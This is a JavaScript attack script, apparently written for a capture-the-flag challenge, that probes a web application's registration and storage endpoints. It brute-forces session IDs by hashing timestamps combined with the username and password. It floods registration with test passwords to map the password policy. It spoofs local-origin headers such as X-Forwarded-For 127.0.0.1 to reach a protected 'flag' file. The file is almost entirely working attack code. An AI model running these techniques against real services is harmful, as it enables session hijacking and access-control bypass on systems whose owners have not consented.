import { req } from './cli.mjs';
import crypto from 'node:crypto';

const md5 = s => crypto.createHash('md5').update(s).digest('hex');
const sha1 = s => crypto.createHash('sha1').update(s).digest('hex');
const sha256 = s => crypto.createHash('sha256').update(s).digest('hex');
const J = b => ({ method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(b) });

// ---------- A. sid 时间戳派生爆破 ----------
async function sample() {
  const u = 'tm' + Math.random().toString(36).slice(2, 8);
  const p = 'pw' + Math.random().toString(36).slice(2, 8);
  const t0 = Date.now();
  const r = await req('/api/register', J({ username: u, password: p }));
  const t1 = Date.now();
  const sid = (r.headers?.['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
  return { u, p, t0, t1, sid };
}

const s = await sample();
console.log('sample:', s.u, s.sid, `${s.t0}..${s.t1}`, 'delta', s.t1 - s.t0, 'ms');

const forms = {
  'sec': t => String(Math.floor(t / 1000)),
  'ms': t => String(t),
  'nano': t => String(t * 1000000),
  'sec*1000': t => String(Math.floor(t / 1000) * 1000),
};
const mixes = {
  'plain': (v) => v,
  'u+v': v => s.u + v,
  'v+u': v => v + s.u,
  'u:p:v': v => s.u + ':' + s.p + ':' + v,
  'u|v': v => s.u + '|' + v,
  'v|u': v => v + '|' + s.u,
};
const hashes = { md5, sha1, 'sha256[:32]': x => sha256(x).slice(0, 32) };

let hit = null;
const lo = s.t0 - 5000, hi = s.t1 + 5000;
for (const [fn, f] of Object.entries(forms)) {
  const step = fn === 'ms' ? 1 : 1000;
  for (let t = lo; t <= hi; t += step) {
    const v = f(t);
    for (const [mn, m] of Object.entries(mixes)) {
      const raw = m(v);
      for (const [hn, h] of Object.entries(hashes)) {
        if (h(raw) === s.sid) hit = `${fn}/${mn}/${hn}`;
      }
    }
  }
}
console.log('timing-derived sid:', hit || 'NO MATCH (window ±5s)');

// ---------- B. 密码策略探测（是否短密码 → 可爆破） ----------
console.log('\n=== password policy ===');
const pws = ['', 'a', 'ab', 'abc', 'abcd', 'abcde', 'a'.repeat(6), 'a'.repeat(7), 'a'.repeat(8),
  'a'.repeat(20), 'a'.repeat(64), 'a'.repeat(72), 'a'.repeat(100), 'a'.repeat(200), 'a'.repeat(1000),
  'a'.repeat(5000), ' ', '  ', '\t', 'a b', '密码123456', 'p@ss', 'P@ssw0rd!'];
for (const p of pws) {
  const u = 'pw' + Math.random().toString(36).slice(2, 8);
  const r = await req('/api/register', J({ username: u, password: p }));
  console.log(`  len=${String(p.length).padEnd(5)} ${String(r.status).padEnd(4)} ${r.text.replace(/\s+/g, ' ').slice(0, 50)}`);
}

// ---------- C. 本地 host 头 / 内网来源（admin=localhost 假设） ----------
console.log('\n=== /cos with local-origin headers ===');
const B = 'blog-assets-1250000000';
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, 'TEXT'])[1];
const hs = [
  { 'X-Forwarded-For': '127.0.0.1' },
  { 'X-Forwarded-For': '127.0.0.1, 127.0.0.1' },
  { 'X-Real-IP': '127.0.0.1' },
  { 'Forwarded': 'for=127.0.0.1' },
  { 'X-Client-IP': '127.0.0.1' },
  { 'True-Client-IP': '127.0.0.1' },
  { 'CF-Connecting-IP': '127.0.0.1' },
  { 'X-Originating-IP': '127.0.0.1' },
  { 'X-Forwarded-Host': 'localhost' },
  { 'X-Forwarded-For': '::1' },
  { 'X-Forwarded-For': '0.0.0.0' },
];
for (const h of hs) {
  const r = await req(`/cos/${B}/flag-part2.txt`, { headers: h });
  console.log(`  ${JSON.stringify(h).padEnd(46)} ${r.status} ${code(r.text)}`);
}
